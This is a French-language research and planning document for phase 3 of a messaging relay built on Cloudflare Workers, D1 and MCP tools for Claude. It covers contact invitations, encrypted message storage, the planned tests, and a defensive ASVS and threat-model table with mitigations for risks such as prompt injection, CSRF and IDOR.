| A3 | `send_message` annoté `destructiveHint: true` (et `idempotentHint: true`, `openWorldHint: true`) | Pattern 2 | Moyen : si Claude déclenche un second écran d'approbation inutile, repasser à `false` ; à observer pendant la vérification de fin de phase |
| A4 | Confirmation de l'invitant après acceptation du lien + e-mail `contact_request` | Pattern 1 | Moyen : friction en plus ; le porteur peut la désactiver (contact actif dès l'acceptation) |
| A5 | Aperçu = titre + 600 caractères de l'objectif ; texte complet et copie après acceptation | Pattern 5 | Faible-moyen : le porteur peut préférer tout voir avant d'accepter |
| A6 | Clé d'idempotence implicite = (destinataire, empreinte, jour UTC) | Pattern 3 | Faible : doublon possible autour de minuit |
| A7 | `content_sha256`, tailles en clair en base | Code Examples 4 | Faible : hypothèse devinable sur contenu court ; remède = ne stocker qu'un HMAC |
| A8 | D1 de production accepte `CREATE TRIGGER` (vérifié seulement en émulation locale ; aucune page de doc consultée ne le confirme) | Pattern 8 | Faible : migration 0007 séparée, retrait possible ; le garde-fou applicatif reste |
| A9 | Limitation d'e-mail : 1 par couple et 10 minutes, 10 par heure et par destinataire ; Resend gratuit 100/jour | Pattern 6 | Faible |
| A10 | Invitations : 7 jours, 10 ouvertes par utilisateur | Pattern 1 | Faible |
| A11 | Taille maximale d'un secret Worker suffisante pour l'anneau JSON (quelques centaines d'octets) | Pattern 4 | Faible |
| A12 | Préfixes d'identifiants `msg_`, `ct_` | Pattern 2/3 | Aucun |
| A13 | Le filtre de nom d'affichage `^[\p{L}\p{M}' .-]{2,80}$` est acceptable pour les utilisateurs | Pitfall 5 | Moyen : exclut des noms avec chiffres ou apostrophes typographiques ; assouplir au besoin |

## Open Questions (RESOLVED)

Résolues le 2026-11-30 au moment de la planification, avec les décisions du porteur consignées dans `.planning/STATE.md` (instruction permanente : les options recommandées sont les décisions) et le contrat `03-UI-SPEC.md` approuvé.

1. **Confirmation de l'invitant (A4).** RESOLVED — décision du porteur du 2026-11-30 : la création d'un contact exige l'accord des deux côtés (l'invité accepte le lien, puis l'invitant confirme). Le flux est inconditionnel : aucune constante de bascule n'est créée (un code mort de plus). E-mail `contact_request` à l'invitant à l'acceptance, e-mail `contact_confirmed` à l'invité à la confirmation (UI-SPEC P17). Plans porteurs : 03-06 (lien affiché une fois, acceptation ou refus par l'invité, aucune ligne `contact` créée), 03-07 (page de confirmation de l'invitant, deux lignes `contact` dans un seul `db.batch`, deux e-mails).
2. **Aperçu avant acceptation (A5).** RESOLVED — décision du porteur du 2026-11-30 : avant acceptation, le destinataire ne voit que des métadonnées (adresse vérifiée de l'expéditeur, nom choisi par l'expéditeur dans une boîte non vérifiée, taille, dates) ; ni titre ni extrait. La constante de longueur d'aperçu n'existe pas (garde de recherche textuelle dans 03-01). Plans porteurs : 03-01 (page de décision minimale du traceur), 03-08 (page de décision complète P15-A).
3. **Valeurs des bornes d'envoi (A2).** RESOLVED — les valeurs de la recherche (20 000 points de code au total, bornes par champ du Pattern 2) sont des constantes exportées de `packages/shared/src/brief.ts` (`BRIEF_LIMITS`), validées en points de code côté serveur ; elles seront réajustées après les mesures du plan 01-07 en ne changeant que ces constantes. Plan porteur : 03-03.
4. **Nom d'affichage.** RESOLVED — `/bienvenue` (phase 2, validée par le porteur) n'est pas modifiée (contraindre la saisie exclurait des noms légitimes, A13). La phase 3 filtre à la sortie : un nom n'atteint Claude que s'il passe `safeLabel()` (`^[\p{L}\p{M}' .-]{2,80}$`, sinon il est omis et le contact est désigné par identifiant et adresse vérifiée) et n'apparaît sur une page web que dans la boîte non vérifiée en ligne (texte échappé, corps 16 px, graisse 400). Plans porteurs : 03-04 (outils), 03-06, 03-07 et 03-08 (pages).
5. **Page de suivi côté expéditeur.** RESOLVED — décision du porteur du 2026-11-30 : reportée à la phase 5. `/messages/:id` est réservée au destinataire ; l'expéditeur reçoit la même page 404 qu'un inconnu (UI-SPEC D12). Sa seule surface web en phase 3 est le compteur d'envois. Plans porteurs : 03-01 (404 uniforme dès le traceur), 03-08.
6. **Emplacement du compteur.** RESOLVED — sur `/messages` (« Envois effectués », UI-SPEC D20), et renvoyé dans chaque reçu (`sendsTotal`). Plans porteurs : 03-03 (reçu), 03-08 (page).

Point additionnel tranché à la planification (Pattern 3 et Pitfall 1 réconciliés) : l'identifiant du message dérive toujours de l'expéditeur, du destinataire, de l'empreinte du contenu et du jour UTC, jamais de la clé fournie par le modèle ; une `idempotency_key` réutilisée pour un autre contenu est refusée comme conflit. Sans cela, une clé régénérée par le modèle créerait un doublon. Plans porteurs : 03-01, 03-03.

## Dépendances de la phase 2 (à revérifier avant de planifier la phase 3)

| Dépend de | Hypothèse prise | Si c'est différent |
|-----------|-----------------|--------------------|
| Table `user` (Better Auth), colonne `id TEXT`, `name`, `email`, `emailVerified` `[CITED: 02-RESEARCH.md Code Example 7]` | clés étrangères `REFERENCES "user"("id")` | adapter le DDL ; vérifier `PRAGMA foreign_keys` (local = 1 `[VERIFIED: scratch workerd run]`) |
| Numérotation des migrations : `0002_auth.sql`, `0003_connector_grant.sql` | la phase 3 démarre à `0004` | renuméroter |
| `next-url.ts` : liste d'autorisation `^/(authorize\?|appareils$|installer$|bienvenue$)` (`02-PATTERNS.md`) | ajouter `/messages`, `/messages/<id>`, `/contacts`, `/invitations/<jeton>` avec validation stricte des segments | sans cela, les liens d'e-mail ne reviennent pas sur la bonne page après connexion |
| Helper d'authentification de test `signInTestUser(email)` + boîte de test en mémoire | deux utilisateurs A et B reliés chacun à un jeton (un `connectAndGetToken` par e-mail) | écrire `connectAs(email)` ; l'e-mail canari actuel est unique par fichier |
| Interface `EmailSender` (`send({to, subject, text, html})`) et `selectSender(env)` | réutilisation telle quelle ; la phase 2 limite `sendVerificationOTP` à `type === 'sign-in'`, indépendant | si l'interface est trop liée à l'OTP, introduire un type de courriel `Mail` générique |
| Composants UI (`Page`, `Card`, `DefinitionList`, `ListRow`, `Tag`, `Button`, `Alert`) et `relay.css` | pages de la phase 3 construites avec | ajouter `Untrusted` (boîte `.untrusted`) et `CopyField` (textarea) au tableau des composants avant de coder |
| `ui/headers.ts` (CSP exactes, `X-Frame-Options`) | une seule fonction d'en-têtes de page | idem |
| Helper de contrôle `Origin` pour les `POST` | réutilisé | l'écrire une fois si la phase 2 ne l'a pas factorisé |
| `mcp/handler.ts` : `McpExtra {props, env, meta}`, garde D1 de révocation, `resolveAccount` | ajouter `ctx` ; lire l'utilisateur depuis les props | la signature de `registerXTool(server, deps)` doit rester celle de `ping` |
| `ROUTE_TEMPLATES` complétée en phase 2 (`/connexion`, `/appareils`, …) | la phase 3 ajoute les siennes sans toucher les autres | conflits de fusion triviaux |
| `/` redirige vers `/installer` ; navigation « app shell » | ajouter « Contacts » et « Messages » à la navigation connectée | selon le UI-SPEC final |
| `PRODUCT_NAME`, `PUBLIC_BASE_URL`, `ASSETS` | variables existantes | — |
| UI-SPEC de la phase 3 | à produire (`/gsd-ui-phase 3`, `ui_phase: true`) : contrats de pages `/contacts`, `/invitations/:token`, `/messages`, `/messages/:id`, tous les textes français | sans lui, les textes d'interface et l'étiquette « Écrit par {nom}, contenu non vérifié » ne sont pas définis (le UI-SPEC de la phase 2 dit « the exact label is set in phase 3 ») |

## Environment Availability

| Dependency | Required By | Available | Version | Fallback |
|------------|------------|-----------|---------|----------|
| Node | scripts, vitest | ✓ | v22.23.5 `[VERIFIED: node --version]` | — |
| vitest + `@cloudflare/vitest-plugin` / workerd | tous les tests | ✓ | 5.1.2 / 1.9.2 `[VERIFIED: vitest run]` | — |
| `wrangler dev` (fumée locale) | smoke | ✓ (phase 1) | 4.168.0 `[CITED: 02-RESEARCH.md]` | — |
| Compte Cloudflare / D1 et secrets réels | déploiement | ✗ | — | émulation locale ; `VAULT_KEYRING` fourni par `.dev.vars` et par les liaisons vitest |
| Resend réel | e-mail réel | ✗ | — | `EmailSender` boîte de test (vitest) et boîte de dev (local) de la phase 2 |
| Vrai Claude (toutes surfaces) | mesures de fidélité, approbation, affichage des résultats | ✗ | — | tests d'outil via `mcpRpc` ; vérification humaine de fin de phase |

**Missing dependencies with no fallback :** aucune pour construire et vérifier en local.
**Missing dependencies with fallback :** les services externes ci-dessus.

Éléments propriétaire (au déploiement, pas à la construction) : générer et poser `wrangler secret put VAULT_KEYRING` (jamais dans le dépôt ; générateur fourni par un script `scripts/gen-keyring.ts`) ; faire vérifier la création des déclencheurs sur le D1 réel au premier `migrations apply --remote`.

## Validation Architecture

### Test Framework
| Property | Value |
|----------|-------|
| Framework | vitest 5.1.2 + `@cloudflare/vitest-plugin` 1.9.2 (workerd) |
| Config file | `apps/server/vitest.config.ts` : ajouter la liaison `VAULT_KEYRING` (anneau de test à 2 clés pour la rotation) |
| Quick run command | `pnpm --filter @relay/server exec vitest run test/<fichier>.test.ts` |
| Full suite command | `pnpm -r run test && pnpm -r run typecheck && pnpm exec biome check .` |

Rappel : le stockage D1/KV est partagé entre les tests d'un même fichier `[VERIFIED: 02-RESEARCH.md]` -> identifiants et e-mails uniques par test.

### Phase Requirements -> Test Map
| Req ID | Behavior | Test Type | Automated Command | File Exists? |
|--------|----------|-----------|-------------------|-------------|
| CONT-01 | lien : jeton haché au repos, usage unique (2e POST refusé), expiration (horloge simulée), GET sans effet (x10, instantané des tables identique), pas d'auto-invitation, contact absent avant confirmation puis deux lignes après, jeton inconnu = 404 identique | integration | `vitest run test/contacts-flow.test.ts` | ❌ Wave 0 |
| CONT-01 | un invité sans session est renvoyé vers `/connexion?next=/invitations/<jeton>` ; `next` hors liste refusé | integration | `vitest run test/contacts-flow.test.ts test/next-url.test.ts` | ❌ / ✅ étendre |
| CONT-03 | deux « Paul » : `send_message` refuse, aucune ligne `message` ni registre, texte avec les deux candidats ; 1 seul -> envoi ; requête de 1 caractère refusée ; >5 correspondances -> pas d'énumération ; aucun outil ne liste tout | integration | `vitest run test/resolve-contact.test.ts` | ❌ Wave 0 |
| SEND-01 / SEND-02 | brief valide envoyé via `mcpRpc` ; champ manquant, trop long, caractère de contrôle, substitut isolé : `isError` lisible sans recopier la valeur | integration | `vitest run test/message-send.test.ts` | ❌ Wave 0 |
| SEND-03 | reçu (id, tailles, SHA-256 = empreinte indépendante) ; 2 appels identiques (avec et sans clé) : 1 message, 1 ligne de registre, `sendsTotal` +1 ; même clé et autre contenu -> `isError` ; échec de lot -> rien | integration | `vitest run test/message-send.test.ts` | ❌ Wave 0 |
| RECV-01 | e-mail dans la boîte de test après envoi ; objet fixe ; corps sans titre ni extrait ; un seul lien du bon hôte ; limitation (2e envoi < 10 min : `suppressed`) ; échec d'envoi n'annule pas le message | integration | `vitest run test/message-notify.test.ts` | ❌ Wave 0 |
| RECV-02 | aperçu limité à 600 caractères, `.untrusted`, deux boutons ; accepter par POST : 1/0/0 changements (premier, second, mauvais utilisateur) ; `Origin` étranger refusé ; refuser terminal ; GET n'écrit pas | integration | `vitest run test/message-page.test.ts` | ❌ Wave 0 |
| RECV-06 | après acceptation : textarea contient exactement la sérialisation canonique ; SHA-256 du téléchargement = reçu ; 404 pour un tiers ; expéditeur en lecture seule ; caractères invisibles repérés | integration | `vitest run test/message-page.test.ts` | ❌ Wave 0 |
| SEC-01 | `no-plaintext` : canari absent des journaux (puits), de l'e-mail, de toutes les tables (dont `instr` sur BLOB) ; AAD ; rotation et ré-enveloppement reprenable ; anneau invalide = échec fermé ; garde de console (Hono par défaut, bibliothèque, objets) ; `tools/list` = liste d'autorisation | integration | `vitest run test/vault.test.ts test/no-plaintext.test.ts test/log-guard.test.ts test/tool-surface.test.ts` | ❌ Wave 0 |
| CRED-01 | une ligne `send/-1` par message ; UPDATE et DELETE du registre rejetés ; compteur affiché sur `/messages` | integration | `vitest run test/credits-ledger.test.ts` | ❌ Wave 0 |
| UI | pas de `<style`, `style=`, `<script` ; CSP exacte par type de page ; pas d'URL distante en `src` | unit | tests UI de la phase 2 étendus | ❌ Wave 0 |
| smoke | A et B se connectent, A envoie, B accepte, lit (réponse complète) contre `wrangler dev` | e2e local | `bash apps/server/scripts/smoke-local.sh` | ✅ à étendre |

### Sampling Rate
- **Per task commit :** le fichier de test touché.
- **Per wave merge :** suite complète + typecheck + biome.
- **Phase gate :** suite verte, fumée locale verte, puis vérification humaine de fin de phase sur un vrai Claude (envoi depuis web, mobile, Desktop, Claude Code ; ouverture du lien d'e-mail sur mobile ; deux « Paul »).

### Wave 0 Gaps
- [ ] `test/helpers/`: `connectAs(email)` (jeton par utilisateur), `twoUsersWithContact()`, `dumpAllTables()` (JSON de toutes les tables), `mcpTool(name, args)` décodant le flux
- [ ] Puits de console injectable (`setConsoleSink`) et réécriture de `captureConsole()` (Pitfall 9)
- [ ] Liaison de test `VAULT_KEYRING` ; `.dev.vars.example` ; `pnpm --filter @relay/server run types`
- [ ] Chemins d'exemple dans `test/log.test.ts` pour chaque nouveau gabarit
- [ ] `packages/shared` : `brief.ts` avec tests unitaires de la sérialisation canonique (CRLF, premier caractère, versions)
- [ ] Fichiers de migration 0004-0007 et test de contrat qui les applique sur une base vide (`applyD1Migrations`)

## Security Domain

### Applicable ASVS Categories (`security_enforcement: true`, `security_asvs_level: 1`)

| ASVS Category | Applies | Standard Control |
|---------------|---------|-----------------|
| V2 Authentication | oui (hérité) | Session Better Auth de la phase 2 sur toutes les pages ; jeton MCP validé par le fournisseur OAuth ; aucune création de session depuis un lien |
| V3 Session Management | oui | Cookies de la phase 2 ; actions d'état seulement sur POST ; `SameSite=Lax` + contrôle d'`Origin` |
| V4 Access Control | oui | Autorisation par `recipient_id = session.user` / `sender_id = session.user` dans la requête SQL elle-même (UPDATE conditionnel) ; 404 identique pour inconnu et interdit ; `to` ne résout que parmi les contacts actifs de l'appelant |
| V5 Input Validation | oui | zod (bornes, regex d'identifiants, clé d'idempotence), rejet des caractères de contrôle et substituts isolés, jetons validés `^[A-Za-z0-9_-]{43}$` avant toute requête |
| V6 Cryptography | oui | WebCrypto natif : AES-256-GCM avec AAD, IV 96 bits aléatoire, clés par message, KEK non extractable ; aucune primitive maison ; secrets jamais journalisés |
| V7 Error handling / logging | oui | `logEvent` strict + garde de console ; `app.onError` générique ; erreurs d'outil sans valeur recopiée |
| V8 Data protection | oui | Chiffré au repos ; `Cache-Control: no-store` sur toute page de contenu ; pas de contenu dans l'e-mail ; D1 en juridiction UE |
| V13 API | oui | Surface MCP en liste d'autorisation testée ; annotations d'outil exactes |
| V14 Config | oui | `VAULT_KEYRING` secret, fail-closed ; CSP et en-têtes du UI-SPEC |

### Known Threat Patterns for this stack

| Pattern | STRIDE | Standard Mitigation |
|---------|--------|---------------------|
| Injection de prompt par un nom de contact ou un texte d'expéditeur renvoyé à Claude | Tampering / Elevation | Jeu de caractères des noms, `safeLabel()`, données en champs structurés, aucun texte d'expéditeur dans un résultat d'outil de la phase 3 |
| Mauvais destinataire par homonymie | Spoofing | Résolution serveur exacte puis préfixe, refus si ambigu, reçu avec e-mail vérifié |
| Lien d'invitation transféré / consommé par un scanner | Spoofing / Tampering | Consommation sur POST, jeton haché, usage unique, confirmation de l'invitant, expiration |
| CSRF sur accepter / refuser / confirmer | Tampering | `Origin` strict + `SameSite=Lax` + POST seulement ; en-tête `X-Frame-Options: DENY` |
| IDOR sur `/messages/:id`, `/contacts/demandes/:id` | Info disclosure | Autorisation dans la clause `WHERE`, 404 uniforme |
| Hameçonnage via e-mail de notification | Spoofing | Aucun texte libre, un seul lien du même hôte, objet fixe, e-mail vérifié de l'expéditeur |
| Bombardement d'e-mails via un contact | DoS | Limitation par couple et par heure, état `suppressed` |
| Fuite de contenu dans les journaux, exceptions, outils de tail | Info disclosure | Garde de console, `onError` générique, canari de bout en bout |
| Confusion visuelle par caractères bidirectionnels ou invisibles | Spoofing | Repères visibles à l'affichage, avertissement, texte original conservé pour l'empreinte |
| Clé maîtresse compromise ou perdue | Info disclosure / DoS | Secret du Worker, anneau versionné, rotation par ré-enveloppement, runbook ; sauvegarde du secret par le porteur (perte = messages illisibles) |
| Lecture de la base par un tiers | Info disclosure | Contenu et titre chiffrés, clé par message, AAD ; seules des métadonnées (tailles, empreinte, dates, identifiants) en clair |
| Clé de réutilisation d'idempotence pour écraser un message | Tampering | Conflit refusé quand l'empreinte diffère ; lien `(sender_id, idem_key)` unique |
| Énumération du carnet par `find_contacts` | Info disclosure | 2 caractères minimum, 5 résultats, `moreMatches` seulement ; plafonds de débit en phase 4 (SEND-05) |

## Sources

### Primary (HIGH confidence)
- Exécutions dans workerd (bac à sable) : WebCrypto (AES-GCM + AAD, enveloppement, `AES-KW`, HKDF, chronométrage), D1 (rollback de lot, `INSERT OR IGNORE`, déclencheurs, clés étrangères, cascade, BLOB `instr`, `meta.changes`), garde de console, `waitUntil`, SDK MCP (validation d'entrée et de sortie), `markdown-it` 15.0.3.
- Dépôt lu cette session : `apps/server/src/{log.ts,index.ts,app.ts,mcp/handler.ts,mcp/server.ts,mcp/tools/ping.ts,mcp/tools/measure-text.ts}`, `apps/server/{wrangler.jsonc,vitest.config.ts,package.json,migrations/0001_image_probe.sql,test/log.test.ts,test/helpers/oauth-flow.ts}`, `.planning/{REQUIREMENTS,ROADMAP,STATE}.md`, `.planning/config.json`, `research/{ARCHITECTURE,PITFALLS,SUMMARY}.md`, `phases/01-…/{SKELETON,SPIKE-LOG}.md`, `phases/02-…/{02-RESEARCH,02-UI-SPEC,02-PATTERNS,02-VALIDATION}.md`.
- `@modelcontextprotocol/server` 2.4.0 `dist/index.mjs` (plafond de corps, `console.warn`), `hono/dist/hono-base.js`, `@cloudflare/workers-oauth-provider/dist/oauth-provider.js` (sorties console).
- https://developers.cloudflare.com/d1/platform/limits/ (taille de ligne / BLOB 2 Mo, 100 paramètres liés)
- https://developers.cloudflare.com/d1/worker-api/d1-database/ (`batch()` transactionnel, annulation)
- https://developers.cloudflare.com/d1/sql-api/foreign-keys/ (clés étrangères appliquées par défaut, `ON DELETE CASCADE`)
- https://claude.com/docs/connectors/building/review-criteria (annotations, séparation lecture/écriture, descriptions)

### Secondary (MEDIUM confidence)
- https://resend.com/docs/api-reference/introduction, https://resend.com/docs/api-reference/emails/send-email, https://resend.com/docs/dashboard/domains/introduction (limites, `Idempotency-Key`, sous-domaine)
- https://modelcontextprotocol.io/specification/2025-06-18/server/tools (annotations non fiables par défaut, erreurs d'outil)

### Tertiary (LOW confidence)
- Existence de déclencheurs sur D1 de production : recherche sans page confirmant ni excluant.
- Plafonds de fidélité des arguments : `SPIKE-LOG.md` section 3 non remplie.

## Metadata

**Confidence breakdown :**
- Standard stack / Vault / D1 / SDK : HIGH, exécuté dans workerd
- Architecture des pages et du flux de contacts : MEDIUM, dépend de la phase 2 non codée et de choix produit signalés
- Pitfalls : HIGH pour ceux qui ont une reproduction (1, 6, 7 partiellement, 8, 9) ; MEDIUM pour les autres

**Research date :** 2026-11-30
**Valid until :** 2026-12-14 (la phase 2 sera codée entre-temps : revoir la section "Dépendances de la phase 2" avant de planifier)
